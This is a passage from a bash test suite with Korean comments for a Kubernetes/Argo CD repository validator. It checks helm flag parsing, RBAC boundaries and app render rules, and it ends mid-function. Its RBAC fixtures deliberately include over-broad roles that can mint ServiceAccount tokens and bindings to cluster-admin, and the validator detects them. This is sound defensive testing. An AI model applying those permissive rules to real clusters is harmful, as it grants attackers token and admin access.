  printf 'apiVersion: v1\nkind: ConfigMap\nmetadata:\n  name: leftover\n' > "$HS_ROOT/platform/cloudflared/charts/leftover.yaml"
}
# hs_case <케이스> <트리를 만드는 명령...> -- <기대 exit> [단언...] — 필터 밖이면 건너뜀으로 센다. 트리를 만들지 못하면 fail_case
hs_case() {
  local name=$1; shift
  local -a build=()
  while [[ $# -gt 0 && $1 != -- ]]; do build+=("$1"); shift; done
  shift
  if ! any_selected "$name"; then skip_cases "$name"; return 0; fi
  mkdir -p "$TMP"
  if "${build[@]}" 2>>"$TMP/helm-src.log"; then
    run_case "$name" "$HS_ROOT" "$@"
  else
    fail_case "$name" "임시 트리를 만들 수 없음 — $(tr -d '\r' < "$TMP/helm-src.log" | tail -n 3 | tr '\n' ' ')"
  fi
}
HS_CM='bootstrap/argocd (rendered) ConfigMap/argocd/argocd-cm'
if command -v kustomize >/dev/null 2>&1; then
  hs_helm=()   # 로컬 차트의 렌더가 성공했다는 단언 — helm이 있을 때만
  if command -v helm >/dev/null 2>&1; then hs_helm=('-[FAIL] 1 KUST'); fi
  #   12.4: helmCharts를 쓰는 kustomization(platform/external-secrets)이 있는데 argocd-cm의 kustomize.buildOptions에 --enable-helm 낱말이 없다
  #     — 다른 옵션만 · 글자는 들어 있지만 낱말이 아님(--enable-helmfoo) · 키 자체가 없음. ok는 여러 옵션 중 하나로 있는 경계(통과)다
  hs_case helm-src-argocd-no-flag hs_tree helm-src-argocd-no-flag no-flag -- 1 \
    "+[FAIL] 12.4 HELM-argocd — $HS_CM: data.\"kustomize.buildOptions\" \"--load-restrictor LoadRestrictionsNone\"에 --enable-helm 낱말 없음" \
    '-[PASS] 12.4 HELM-argocd' '-[FAIL] 12.5' "${hs_helm[@]}"
  hs_case helm-src-argocd-helmfoo hs_tree helm-src-argocd-helmfoo helmfoo -- 1 \
    "+[FAIL] 12.4 HELM-argocd — $HS_CM: data.\"kustomize.buildOptions\" \"--enable-helmfoo\"에 --enable-helm 낱말 없음" \
    '-[PASS] 12.4 HELM-argocd' "${hs_helm[@]}"
  hs_case helm-src-argocd-no-key hs_tree helm-src-argocd-no-key no-key -- 1 \
    "+[FAIL] 12.4 HELM-argocd — $HS_CM: data.\"kustomize.buildOptions\" 없음" \
    '-[PASS] 12.4 HELM-argocd' "${hs_helm[@]}"
  hs_case helm-src-argocd-ok hs_tree helm-src-argocd-ok ok -- 1 \
    "+[PASS] 12.4 HELM-argocd — helmCharts를 쓰는 kustomization 1개 → $HS_CM data.\"kustomize.buildOptions\" \"--load-restrictor LoadRestrictionsNone --enable-helm\"에 --enable-helm 있음" \
    '+[PASS] 12.5 HELM-chartsdir' '-[FAIL] 12.' '-[FAIL] 11.' "${hs_helm[@]}"
  #   (B1 · 2026-09-30 G4 리뷰) `--enable-helm=<참값>`도 낱말로 받는다(pflag ParseBool) · 같은 플래그가 여럿이면 마지막 값이 이긴다(pflag) —
  #     eq-true는 앞의 =false를 뒤의 =true가 이기는 통과 경계, eq-false는 앞의 맨 --enable-helm을 뒤의 =false가 이기는 실패다
  hs_case helm-src-argocd-eq-true hs_tree helm-src-argocd-eq-true eq-true -- 1 \
    "+[PASS] 12.4 HELM-argocd — helmCharts를 쓰는 kustomization 1개 → $HS_CM data.\"kustomize.buildOptions\" \"--enable-helm=false --load-restrictor LoadRestrictionsNone --enable-helm=true\"에 --enable-helm 있음" \
    '-[FAIL] 12.' "${hs_helm[@]}"
  hs_case helm-src-argocd-eq-false hs_tree helm-src-argocd-eq-false eq-false -- 1 \
    "+[FAIL] 12.4 HELM-argocd — $HS_CM: data.\"kustomize.buildOptions\" \"--enable-helm --load-restrictor LoadRestrictionsNone --enable-helm=false\"의 마지막 --enable-helm 낱말 \"--enable-helm=false\"이 참이 아니다" \
    '-[PASS] 12.4 HELM-argocd' '-낱말 없음' "${hs_helm[@]}"
  #   eq-invalid: 값이 참·거짓 낱말이 아닌 `--enable-helm=yes` 뒤에 맨 `--enable-helm` — pflag는 읽지 못하는 값에서 인자 해석을 멈춘다(kustomize build
  #     실패). 마지막 낱말만 보면 통과했을 설정이다
  hs_case helm-src-argocd-eq-invalid hs_tree helm-src-argocd-eq-invalid eq-invalid -- 1 \
    "+[FAIL] 12.4 HELM-argocd — $HS_CM: data.\"kustomize.buildOptions\" \"--enable-helm=yes --enable-helm\"의 --enable-helm 낱말 \"--enable-helm=yes\"의 값을 pflag가 참·거짓으로 읽지 못한다" \
    '-[PASS] 12.4 HELM-argocd' '-낱말 없음' '-참이 아니다' "${hs_helm[@]}"
  #   eq-space: 마지막 `--enable-helm=false`를 U+2028로 앞 낱말에 붙였다 — strings.Fields(unicode.IsSpace)는 U+2028에서 나눈다. 낱말 정규식이 RE2의 \s
  #     집합이면 그 거짓이 한 낱말 안에 숨어 통과한다(yq의 to_json은 값의 U+2028을 JSON 유니코드 이스케이프로 적는다 — 아래 단언의 역슬래시 둘은
  #     bash 큰따옴표 안에서 하나가 된다)
  hs_case helm-src-argocd-eq-space hs_tree helm-src-argocd-eq-space eq-space -- 1 \
    "+[FAIL] 12.4 HELM-argocd — $HS_CM: data.\"kustomize.buildOptions\" \"--enable-helm --load-restrictor LoadRestrictionsNone\\u2028--enable-helm=false\"의 마지막 --enable-helm 낱말 \"--enable-helm=false\"이 참이 아니다" \
    '-[PASS] 12.4 HELM-argocd' '-낱말 없음' "${hs_helm[@]}"
else
  for c in no-flag helmfoo no-key ok eq-true eq-false eq-invalid eq-space; do
    hs_case "helm-src-argocd-$c" hs_tree "helm-src-argocd-$c" "$c" -- 1 '+[SKIP] 12.4 HELM-argocd — 도구 없음(kustomize)'
  done
fi
#   (F9 · 2026-09-30 G4 리뷰) 저장소 루트에서 bootstrap/argocd가 없다 — helmCharts를 쓰는 kustomization이 있는데 Argo CD 설정을 판정할 수 없어
#     FAIL(fail-closed). 부분 트리에서는 같은 부재가 "대상 없음"이므로(helm-src-repo 단언) 루트 판별을 픽스처로 돌린다 — 검사 13의 rbac-root-*와
#     같은 방식(임시 트리의 tests/에 validate.sh 사본). 12.4의 부재 판정은 렌더를 보지 않아 kustomize 유무와 무관하다(로컬 차트는 검사 1이
#     네트워크로 차트를 받으러 가지 않게 둔다)
HS_RT="$TMP/helm-src-root-no-argocd"
hs_root_tree() { # → 전역 HS_ROOT (if 조건 안 — 단계마다 확인)
  HS_ROOT=$HS_RT
  mkdir -p "$HS_ROOT/tests" || return 1
  cp -R "$FIX/helm-src/tree/platform" "$HS_ROOT/" || return 1
  cp "$VALIDATE" "$HS_ROOT/tests/validate.sh" || return 1
  hs_local_chart "$HS_ROOT" platform/external-secrets external-secrets "$HS_ES_VER"
}
hs_case helm-src-root-no-argocd hs_root_tree -- 1 --script "$HS_RT/tests/validate.sh" \
  '+[FAIL] 12.4 HELM-argocd — bootstrap/argocd/kustomization.yaml 없음 — helmCharts를 쓰는 kustomization 1개가 있는데 Argo CD 설정(argocd-cm)을 판정할 수 없다(fail-closed)' \
  '-[PASS] 12.4 HELM-argocd'
#   12.5: 캐시 자리 밖의 charts 둘 — pod 이름이 charts(apps/charts/overlays/dev) · helmCharts를 쓰지 않는 kustomization 아래. 캐시 자리
#     (helmCharts를 쓰는 platform/external-secrets 바로 아래)와 그 안의 하위 차트 자리(…/external-secrets/charts)는 걸리지 않는다
hs_case helm-src-chartsdir hs_tree_chartsdir -- 1 \
  '+[FAIL] 12.5 HELM-chartsdir — apps/charts/: 이름이 charts인 디렉터리 — 부모 apps/에 kustomization이 없다' \
  '+[FAIL] 12.5 HELM-chartsdir — platform/cloudflared/charts/: 이름이 charts인 디렉터리 — 부모 platform/cloudflared/의 kustomization이 helmCharts를 쓰지 않는다' \
  '-[FAIL] 12.5 HELM-chartsdir — platform/external-secrets/' '-[PASS] 12.5 HELM-chartsdir'

# --- 검사 13: 권한 경계(T047 G4b · 계약 §validate.yml 4 「(T047) 권한 경계 — 문자열이 아니라 규칙 구조로 본다」) ---------------------
# 모든 트리가 부분 트리다 — exit 1은 무관한 FAIL로도 나므로 판정 근거가 아니다. 근거는 하위 코드의 `+[FAIL] 13.x` 단언, 그룹 PASS 줄이 없다는
# `-[PASS] 13 RBAC`, 그리고 그 트리의 결함이 다른 하위 코드로 번지지 않는다는 `-[FAIL] 13.x`다. 대조군(걸리면 안 되는 객체)은 `-` 단언으로 짚는다.
# "통과해야 하는 것"(경계)은 rbac/pass 한 트리에 모아 그룹 PASS 줄(개수 포함)을 단언한다. 렌더를 보는 검사라 kustomize가 없으면 모든 케이스가
# "도구 없음"(SKIP)이 정답이다. helm·네트워크는 쓰지 않는다.
RB_CASES='token extref builtin-name subject reloader-subject aggregation render-fail pass'
RB_ALL13=('-[FAIL] 13.0' '-[FAIL] 13.1' '-[FAIL] 13.2' '-[FAIL] 13.3' '-[FAIL] 13.4' '-[FAIL] 13.5' '-[FAIL] 13.6')
rb_others() { # <이 트리가 거는 하위 코드(예: 13.1)> — 그 밖의 13.x FAIL이 없다는 음성 단언 목록 → 전역 RB_NEG
  local a
  RB_NEG=('-[PASS] 13 RBAC')
  for a in "${RB_ALL13[@]}"; do [[ $a == "-[FAIL] $1" ]] || RB_NEG+=("$a"); done
}
RB_PASS_BODY='Role 4 · ClusterRole 7 · 바인딩 6장(RoleBinding 2 · ClusterRoleBinding 4) · 주체 6개 모두 이름을 다 적은 ServiceAccount · 토큰 발급 규칙을 가진 역할 2개(ClusterRole/argocd-application-controller · Role/external-secrets/eso-token-create) · 렌더되지 않은 ClusterRole을 가리키는 바인딩 2장(ClusterRoleBinding/agent-view-view → view · ClusterRoleBinding/vault-server-binding → system:auth-delegator) · Role을 가리키는 RoleBinding 1장 모두 같은 ns의 렌더된 Role · 내장 역할 이름의 ClusterRole 0 · aggregationRule 0 · aggregate-to-* 라벨 ClusterRole 5개(cert-manager-cluster-view · cert-manager-edit · cert-manager-view · external-secrets-edit · external-secrets-view) · Reloader 주체(ServiceAccount reloader/reloader) 바인딩은 platform/reloader 렌더에만 — 그 렌더 안 0장(장수·모양은 검사 10)'
if command -v kustomize >/dev/null 2>&1; then
  #   token: 기준선 밖 역할의 토큰 발급 규칙 ⓐ–ⓓ(platform/cloudflared) · 기준선 ②(Role external-secrets/eso-token-create)의 모양 불일치 —
  #     ⓔ resourceNames 하나 더(platform/external-secrets) · ⓕ resourceNames 없음(platform/vault) · ⓖ 토큰 발급 규칙 둘(platform/openfga) ·
  #     ⓗ 다른 렌더(platform/cloudflared)가 같은 이름으로 넓은 규칙. 같은 이름은 나타난 것마다 판정한다(기준선 밖이라고 하지 않고 모양으로 건다) ·
  #     ⓘ resources ["*/token"] 하나뿐인 규칙(platform/cloudflared — RBAC ResourceMatches가 `*/<subresource>`를 와일드카드로 읽는다 · 계약 2026-09-30 추가) ·
  #     ⓙ 기준선 ②의 resourceNames가 빈 목록(platform/dragonfly — RBAC에서 빈 목록은 "제한 없음"이다 · 2026-09-30 G4 리뷰 F9: 빈 목록 분기의 고유 문구를 짚는다)
  RB_TOK='+[FAIL] 13.1 RBAC-token — '
  RB_CF='platform/cloudflared (rendered)'
  RB_ESO='Role/external-secrets/eso-token-create'
  rb_others 13.1
  run_case rbac-token "$FIX/rbac/token" 1 \
    "${RB_TOK}$RB_CF Role/cloudflared/sa-token 규칙 #2(apiGroups [\"\"] · resources [\"serviceaccounts/token\"] · verbs [\"create\"]): ServiceAccount 토큰 발급 규칙 — 기준선(ClusterRole/argocd-application-controller · $RB_ESO) 밖의 역할이다" \
    "${RB_TOK}$RB_CF Role/cloudflared/core-wild 규칙 #1(apiGroups [\"\"] · resources [\"*\"] · verbs [\"*\"]): ServiceAccount 토큰 발급 규칙" \
    "${RB_TOK}$RB_CF Role/cloudflared/sa-subwild 규칙 #1(apiGroups [\"\"] · resources [\"serviceaccounts/*\"] · verbs [\"create\"]): ServiceAccount 토큰 발급 규칙" \
    "${RB_TOK}$RB_CF ClusterRole/all-wild 규칙 #1(apiGroups [\"*\"] · resources [\"*/*\"] · verbs [\"create\"]): ServiceAccount 토큰 발급 규칙" \
    "${RB_TOK}$RB_CF Role/cloudflared/any-token 규칙 #1(apiGroups [\"\"] · resources [\"*/token\"] · verbs [\"create\"]): ServiceAccount 토큰 발급 규칙" \
    "${RB_TOK}platform/external-secrets (rendered) $RB_ESO 규칙 #1: resourceNames 집합 [\"eso-ca-reader\",\"eso-data\",\"eso-dev\",\"eso-extra\",\"eso-platform\",\"eso-prod\"] ≠ 기준선 ② [\"eso-ca-reader\",\"eso-data\",\"eso-dev\",\"eso-platform\",\"eso-prod\"]" \
    "${RB_TOK}platform/vault (rendered) $RB_ESO 규칙 #1: resourceNames 없음" \
    "${RB_TOK}platform/openfga (rendered) $RB_ESO: 토큰 발급 규칙 2개 ≠ 1" \
    "${RB_TOK}platform/openfga (rendered) $RB_ESO 규칙 #2: resourceNames 집합 [\"external-secrets\"] ≠ 기준선 ②" \
    "${RB_TOK}$RB_CF $RB_ESO 규칙 #1: apiGroups·resources·verbs가 기준선 ②와 다르다 — 실제 apiGroups [\"\"] · resources [\"*\"] · verbs [\"*\"]" \
    "${RB_TOK}$RB_CF $RB_ESO 규칙 #1: resourceNames 없음" \
    "${RB_TOK}platform/dragonfly (rendered) $RB_ESO 규칙 #1: resourceNames가 빈 목록 — 제한이 없다" \
    "-[FAIL] 13.1 RBAC-token — platform/dragonfly (rendered) $RB_ESO 규칙 #1: resourceNames 집합" \
    "-[FAIL] 13.1 RBAC-token — $RB_CF Role/cloudflared/sa-token 규칙 #1" \
    "-[FAIL] 13.1 RBAC-token — $RB_CF $RB_ESO 규칙 #1(" \
    "-[FAIL] 13.1 RBAC-token — platform/openfga (rendered) $RB_ESO 규칙 #1" \
    "-[FAIL] 13.1 RBAC-token — platform/external-secrets (rendered) $RB_ESO 규칙 #1: apiGroups" \
    "-[FAIL] 13.1 RBAC-token — platform/external-secrets (rendered) $RB_ESO: 토큰 발급 규칙" \
    "-[FAIL] 13.1 RBAC-token — platform/vault (rendered) $RB_ESO: 토큰 발급 규칙" \
    "${RB_NEG[@]}"
  #   extref: 렌더에 없는 ClusterRole을 가리키는 바인딩 ⓐ–ⓓ(기준선은 바인딩 kind · 이름 · 대상 이름의 세 값) · 다른 ns에만 있는 Role(ⓔ) ·
  #     ClusterRoleBinding → Role(ⓕ) · roleRef.kind가 둘 밖(ⓖ). 기준선 vault-server-binding(platform/vault)은 걸리지 않는다
  RB_EXT='+[FAIL] 13.2 RBAC-extref — platform/policies (rendered) '
  rb_others 13.2
  run_case rbac-extref "$FIX/rbac/extref" 1 \
    "${RB_EXT}ClusterRoleBinding/grant-all → ClusterRole 'cluster-admin': 그 이름의 ClusterRole이 어느 렌더에도 없다(내장 역할 등 — 규칙을 볼 수 없다)" \
    "${RB_EXT}RoleBinding/jt-dev/dev-edit → ClusterRole 'edit': 그 이름의 ClusterRole이 어느 렌더에도 없다" \
    "${RB_EXT}ClusterRoleBinding/agent-view-view → ClusterRole 'admin': 그 이름의 ClusterRole이 어느 렌더에도 없다" \
    "${RB_EXT}ClusterRoleBinding/agent-view-extra → ClusterRole 'view': 그 이름의 ClusterRole이 어느 렌더에도 없다" \
    "${RB_EXT}RoleBinding/jt-dev/cross-ns → Role 'only-in-prod': 같은 ns(jt-dev)의 그 Role이 어느 렌더에도 없다" \
    "${RB_EXT}ClusterRoleBinding/crb-to-role → Role 'only-in-prod': ClusterRoleBinding은 Role을 가리킬 수 없다" \
    "${RB_EXT}RoleBinding/jt-dev/odd-kind: roleRef.kind 'Group' — Role·ClusterRole만" \
    '-[FAIL] 13.2 RBAC-extref — platform/vault (rendered)' \
    "${RB_NEG[@]}"
  #   builtin-name: 내장 역할 이름의 ClusterRole(view · system:custom) — 그것을 가리키는 바인딩 둘은 13.2가 아니라 13.3(역할 쪽)으로 잡힌다
  RB_BI='+[FAIL] 13.3 RBAC-builtin-name — platform/monitoring (rendered) ClusterRole/'
  rb_others 13.3
  run_case rbac-builtin-name "$FIX/rbac/builtin-name" 1 \
    "${RB_BI}view: 내장 역할의 이름(cluster-admin·admin·edit·view · system: 접두) 금지" \
    "${RB_BI}system:custom: 내장 역할의 이름(cluster-admin·admin·edit·view · system: 접두) 금지" \
    "${RB_NEG[@]}"
  #   subject: Group · User(ServiceAccount의 사용자 이름 표기) · namespace 없는 SA · name이 빈 SA · 둘째 주체만 Group · subjects가 맵.
  #     ok-sa와 mixed의 첫 주체는 걸리지 않는다. User system:serviceaccount:reloader:reloader는 13.4가 걸고 13.5(SA 주체만 본다)는 걸지 않는다
  RB_SUB='+[FAIL] 13.4 RBAC-subject — platform/monitoring (rendered) RoleBinding/monitoring/'
  rb_others 13.4
  run_case rbac-subject "$FIX/rbac/subject" 1 \
    "${RB_SUB}group-sa 주체 #1 kind 'Group' name 'system:serviceaccounts': 주체는 이름을 다 적은 ServiceAccount뿐이다" \
    "${RB_SUB}user-sa 주체 #1 kind 'User' name 'system:serviceaccount:reloader:reloader': 주체는 이름을 다 적은 ServiceAccount뿐이다" \
    "${RB_SUB}sa-no-ns 주체 #1 ServiceAccount 'prometheus': namespace가 비었다" \
    "${RB_SUB}sa-empty-name 주체 #1 ServiceAccount: name이 비었다" \
    "${RB_SUB}mixed 주체 #2 kind 'Group' name 'system:authenticated'" \
    "${RB_SUB}subjects-map: subjects가 목록이 아니다(태그 !!map)" \
    '-[FAIL] 13.4 RBAC-subject — platform/monitoring (rendered) RoleBinding/monitoring/mixed 주체 #1' \
    '-[FAIL] 13.4 RBAC-subject — platform/monitoring (rendered) RoleBinding/monitoring/ok-sa' \
    "${RB_NEG[@]}"
  #   reloader-subject: platform/reloader 밖(platform/cloudflared)의 RoleBinding과 ClusterRoleBinding(둘째 주체)이 ServiceAccount reloader/reloader를
  #     주체로 가진다. platform/reloader 렌더 안의 바인딩(대조군)은 걸리지 않는다
  RB_RS='+[FAIL] 13.5 RBAC-reloader-subject — platform/cloudflared (rendered) '
  rb_others 13.5
  run_case rbac-reloader-subject "$FIX/rbac/reloader-subject" 1 \
    "${RB_RS}RoleBinding/cloudflared/reloader-read 주체 #1 ServiceAccount reloader/reloader: platform/reloader 밖의 렌더가 Reloader에게 권한을 준다" \
    "${RB_RS}ClusterRoleBinding/reloader-extra 주체 #2 ServiceAccount reloader/reloader: platform/reloader 밖의 렌더가 Reloader에게 권한을 준다" \
    '-[FAIL] 13.5 RBAC-reloader-subject — platform/reloader (rendered)' \
    '-[FAIL] 13.5 RBAC-reloader-subject — platform/cloudflared (rendered) ClusterRoleBinding/reloader-extra 주체 #1' \
    "${RB_NEG[@]}"
  #   aggregation: aggregationRule · 기준선 밖 이름의 aggregate-to-view: "true" · 값이 "false"인 라벨(그래도 FAIL). 기준선 이름 cert-manager-view는 걸리지 않는다
  RB_AG='+[FAIL] 13.6 RBAC-aggregation — platform/monitoring (rendered) ClusterRole/'
  rb_others 13.6
  run_case rbac-aggregation "$FIX/rbac/aggregation" 1 \
    "${RB_AG}agg-parent: aggregationRule 금지" \
    "${RB_AG}extra-view: aggregate-to-* 라벨 [\"rbac.authorization.k8s.io/aggregate-to-view\"] — 기준선(" \
    "${RB_AG}extra-false: aggregate-to-* 라벨 [\"rbac.authorization.k8s.io/aggregate-to-edit\"] — 기준선(" \
    '-[FAIL] 13.6 RBAC-aggregation — platform/cert-manager (rendered)' \
    '-[FAIL] 13.6 RBAC-aggregation — platform/monitoring (rendered) ClusterRole/agg-parent: aggregate-to-*' \
    "${RB_NEG[@]}"
  #   render-fail: 렌더에 실패하는 kustomization이 섞인 트리 — 합친 집합이 불완전하므로 그룹 PASS 줄이 없다(fail-closed)
  rb_others 13.0
  run_case rbac-render-fail "$FIX/rbac/render-fail" 1 \
    '+[FAIL] 13.0 RBAC-render — 렌더가 없는 kustomization 1개 [platform/monitoring]' \
    "${RB_NEG[@]}"
  #   pass(경계): 토큰이 아닌 규칙(serviceaccounts create · apps 그룹 와일드카드 · 규칙 둘에 나뉜 조건) · 기준선 ①(이름만)과 ②(resourceNames 순서만
  #     다르다) · 다른 렌더가 정의한 ClusterRole을 가리키는 바인딩 · 기준선 바인딩 2장 · 기준선 이름의 aggregate-to-* 라벨 ClusterRole 5장
  run_case rbac-pass "$FIX/rbac/pass" 1 \
    "+[PASS] 13 RBAC — 렌더 7개 합산(부분 트리 — 기준선 밖의 것만 본다) — $RB_PASS_BODY" \
    '-[FAIL] 13.'
else
  for c in $RB_CASES; do
    run_case "rbac-$c" "$FIX/rbac/$c" 1 '+[SKIP] 13 RBAC — 도구 없음(kustomize)'
  done
fi

# --- 검사 13 · 저장소 루트(완전성) — 임시 트리(tests/.tmp) ------------------------------------------------------------------------
# "기준선의 것이 있는가"는 --root가 **스크립트의 저장소 루트**일 때만 판정한다(부분 트리 픽스처는 기준선 밖의 것만 본다). 그 분기를 픽스처로
# 돌리려고 임시 트리의 tests/에 validate.sh 사본을 넣고(스크립트는 자기 위치의 부모를 저장소 루트로 삼는다) 그 트리를 --root로 준다.
#   rbac-root-ok      = fixtures/rbac/pass(기준선 전부) — 부분 트리 실행(rbac-pass)과 같은 줄에 모드만 "저장소 루트"
#   rbac-root-missing = 빈 트리 — 기준선의 역할 2 · 바인딩 2 · 라벨 ClusterRole 5가 모두 없다(렌더가 0개여도 "대상 없음" PASS가 아니다)
RB_ROOT=''
rb_root_tree() { # <케이스> [<fixtures/rbac 아래 트리>] — 임시 트리 + validate.sh 사본 → 전역 RB_ROOT (if 조건 안 — 단계마다 확인)
  RB_ROOT="$TMP/$1"
  mkdir -p "$RB_ROOT/tests" || return 1
  if [[ -n ${2:-} ]]; then cp -R "$FIX/rbac/$2/." "$RB_ROOT/" || return 1; fi
  cp "$VALIDATE" "$RB_ROOT/tests/validate.sh"
}
rb_root_case() { # <케이스> <트리|''> <기대 exit> [단언...] — 필터 밖이면 건너뜀으로 센다. 트리를 만들지 못하면 fail_case
  local name=$1 src=$2; shift 2
  if ! any_selected "$name"; then skip_cases "$name"; return 0; fi
  mkdir -p "$TMP"
  if rb_root_tree "$name" "$src" 2>>"$TMP/rbac-root.log"; then
    run_case "$name" "$RB_ROOT" "$@" --script "$RB_ROOT/tests/validate.sh"
  else
    fail_case "$name" "임시 트리를 만들 수 없음 — $(tr -d '\r' < "$TMP/rbac-root.log" | tail -n 3 | tr '\n' ' ')"
  fi
}
if command -v kustomize >/dev/null 2>&1; then
  rb_root_case rbac-root-ok pass 1 \
    "+[PASS] 13 RBAC — 렌더 7개 합산(저장소 루트 — 기준선 전부 있음) — $RB_PASS_BODY" \
    '-[FAIL] 13.'
  RB_RM='저장소 루트에 기준선의 '
  rb_root_case rbac-root-missing '' 1 \
    "+[FAIL] 13.1 RBAC-token — ${RB_RM}토큰 발급 역할 ClusterRole/argocd-application-controller 없음" \
    "+[FAIL] 13.1 RBAC-token — ${RB_RM}토큰 발급 역할 Role/external-secrets/eso-token-create 없음" \
    "+[FAIL] 13.2 RBAC-extref — ${RB_RM}바인딩 ClusterRoleBinding/agent-view-view → ClusterRole 'view' 없음" \
    "+[FAIL] 13.2 RBAC-extref — ${RB_RM}바인딩 ClusterRoleBinding/vault-server-binding → ClusterRole 'system:auth-delegator' 없음" \
    "+[FAIL] 13.6 RBAC-aggregation — ${RB_RM}aggregate-to-* 라벨 ClusterRole 'cert-manager-cluster-view' 없음" \
    "+[FAIL] 13.6 RBAC-aggregation — ${RB_RM}aggregate-to-* 라벨 ClusterRole 'external-secrets-view' 없음" \
    '-[PASS] 13 RBAC' '-[FAIL] 13.0' '-[FAIL] 13.3' '-[FAIL] 13.4' '-[FAIL] 13.5'
else
  rb_root_case rbac-root-ok pass 1 '+[SKIP] 13 RBAC — 도구 없음(kustomize)'
  rb_root_case rbac-root-missing '' 1 '+[SKIP] 13 RBAC — 도구 없음(kustomize)'
fi

# --- T075 · 앱 렌더 검사(3.9 · 14.0–14.8) · Argo CD 자기 관리 경로(7.1 · 7.5) · AppProject(13.7) — 임시 트리(tests/.tmp) -------------------
# 계약 §validate.yml 3 · 4 · 6 「(T075 보정 2026-11-17)」. 검사 번호 · 이름 · FAIL 조건의 정본은 설계 design/t075-design.md D9이고 케이스 이름은 그 표의
# 부정 픽스처 이름이다(앞에 붙인 것 없음). 트리는 커밋하지 않고 tests/.tmp/<케이스>에 만든다 — 결함이 positive 앱 부분 위의 변이 한두 줄이라서다:
#   ap_app이 positive의 앱 부분(apps/identity-admin · clusters/oci-k3s/apps/identity-admin-{dev,prod}.yaml)을 복사하고, 케이스마다 ap_patch(overlay
#   kustomization의 patches 끝에 패치 하나 — JSON6902 또는 전략 병합) · ap_yq(yq -i) · ap_put(파일) · ap_res(resources 끝에 항목)로 결함을 넣는다.
#   변이 없는 사본 app-base-ok가 새 코드 전부 PASS임을 먼저 단언한다 — 그래서 변이 케이스의 FAIL은 그 변이에서만 온다(격리).
# 모든 트리가 부분 트리다(5.x 등이 FAIL — exit 1은 판정 근거가 아니다). 근거는 `+[FAIL] <코드> — …` 고유 단언 · 그 코드의 그룹 PASS 줄이 없다는
# `-[PASS] <코드>` · 다른 새 코드로 번지지 않는다는 `-[FAIL] <코드>`(ap_neg)다. 결함이 여러 코드에 걸리는 것이 정답인 케이스는 ap_neg에 그 코드를 함께 준다.
# 렌더를 보므로 kustomize가 없으면 SKIP이 정답이다(아래 else). helm은 쓰지 않는다(tests-helm-values의 helmCharts는 14.8 키 판정 대상일 뿐이다 —
# 렌더는 실패한다). 원격 ref 케이스는 example.invalid이고 validate.sh가 apps/** · tests/** 렌더를 네트워크 없이 돌린다(검사 1 「네트워크 없는 렌더」 —
# 닫힌 로컬 프록시 · git 원격 프로토콜 금지). 그 밖의 범위에서 원격을 끄는 케이스는 AP_NONET(같은 차단을 validate.sh 전체에)으로 돈다. 검사 14.8 ·
# 11.7 · 14.9는 렌더 전에 원본을 본다.
AP_ROOT=''
AP_FIX="$FIX/positive"
AP_OV='apps/identity-admin/overlays'
AP_DEV="$AP_OV/dev (rendered)"
AP_PROD="$AP_OV/prod (rendered)"
AP_ALL=('3.9 ES-app' '7.5 WAVE-argocd-placeholder' '13.7 RBAC-appproject' '14.0 APP-app' '14.1 APP-env' '14.2 APP-cm' '14.3 APP-ingress'
  '14.4 APP-values' '14.5 APP-hook' '14.6 APP-image' '14.7 APP-kinds' '14.8 APP-remote'
  '11.7 FMT-kust-keys' '11.6 FMT-dirsource-files' '14.9 APP-kust-keys')   # 뒤 셋 = T075 보정 2026-11-18(GP-1 리뷰 · 11.7은 번호 정정 — 처음 11.5)
ap_neg() { # <이 케이스가 거는 코드…(예: '14.3 APP-ingress')> → 전역 AP_NEG: 그 코드의 그룹 PASS 줄 없음 + 그 밖 새 코드의 FAIL 없음
  local a c keep
  AP_NEG=()
  for c in "$@"; do AP_NEG+=("-[PASS] $c"); done
  for a in "${AP_ALL[@]}"; do
    keep=1
    for c in "$@"; do [[ $a == "$c" ]] && keep=0; done
    [[ $keep == 0 ]] || AP_NEG+=("-[FAIL] $a")
  done
}
ap_new() { # <케이스> — 빈 임시 트리 → 전역 AP_ROOT
  AP_ROOT="$TMP/$1"
  rm -rf -- "$AP_ROOT" && mkdir -p "$AP_ROOT"
}
ap_app() { # <케이스> — positive의 앱 부분 사본(apps/identity-admin + Application 파일 둘)
  ap_new "$1" || return 1
  mkdir -p "$AP_ROOT/apps" "$AP_ROOT/clusters/oci-k3s/apps" || return 1
  cp -R "$AP_FIX/apps/identity-admin" "$AP_ROOT/apps/" || return 1
  cp "$AP_FIX/clusters/oci-k3s/apps/identity-admin-dev.yaml" "$AP_FIX/clusters/oci-k3s/apps/identity-admin-prod.yaml" "$AP_ROOT/clusters/oci-k3s/apps/"
}
ap_put() { # <트리 기준 파일> <줄>... — 파일을 쓴다(줄마다 개행 · 디렉터리를 만든다)
  local f="$AP_ROOT/$1"; shift
  mkdir -p "$(dirname "$f")" && printf '%s\n' "$@" > "$f"
}
ap_yq() { # <트리 기준 파일> <yq 식> — 제자리 변경
  yq -i "$2" "$AP_ROOT/$1"
}
ap_res() { # <트리 기준 kustomization> <항목> — resources 끝에 항목 하나
  AP_PR=$2 yq -i '.resources += [strenv(AP_PR)]' "$AP_ROOT/$1"
}
ap_patch() { # <dev|prod> <target kind> <target name> <패치 줄>... — overlay kustomization의 patches 끝에 패치 하나(줄을 개행으로 잇는다)
  local ov=$1 k=$2 n=$3 p; shift 3
  p=$(printf '%s\n' "$@")
  AP_PK=$k AP_PN=$n AP_PP=$p yq -i '.patches += [{"target": {"kind": strenv(AP_PK), "name": strenv(AP_PN)}, "patch": strenv(AP_PP)}]' \
    "$AP_ROOT/$AP_OV/$ov/kustomization.yaml"
}
ap_case() { # <케이스> <기대 exit> [단언...] — 트리는 apb_<케이스(- → _)>가 만든다. 필터 밖이면 건너뜀으로 센다. 트리를 만들지 못하면 fail_case
  local name=$1 build="apb_${1//-/_}"; shift
  if ! any_selected "$name"; then skip_cases "$name"; return 0; fi
  mkdir -p "$TMP"
  if "$build" "$name" 2>>"$TMP/app.log"; then
    run_case "$name" "$AP_ROOT" "$@"
  else
    fail_case "$name" "임시 트리를 만들 수 없음 — $(tr -d '\r' < "$TMP/app.log" | tail -n 3 | tr '\n' ' ')"
  fi
}
# 자주 쓰는 패치 조각 — Deployment identity-admin의 web(containers/0)에 env 하나 · 컨테이너 하나 더하기
ap_web_env() { ap_patch dev Deployment identity-admin '- op: add' '  path: /spec/template/spec/containers/0/env/-' '  value:' "    name: $2" "    value: $3"; }
AP_CM_REF=('      envFrom:' '        - configMapRef:' '            name: identity-admin-config' '        - secretRef:' '            name: identity-admin-env')
ap_add_container() { # <이름> <image> [env 이름 env 값] — Deployment identity-admin에 컨테이너 하나(envFrom은 pod 표 그대로)
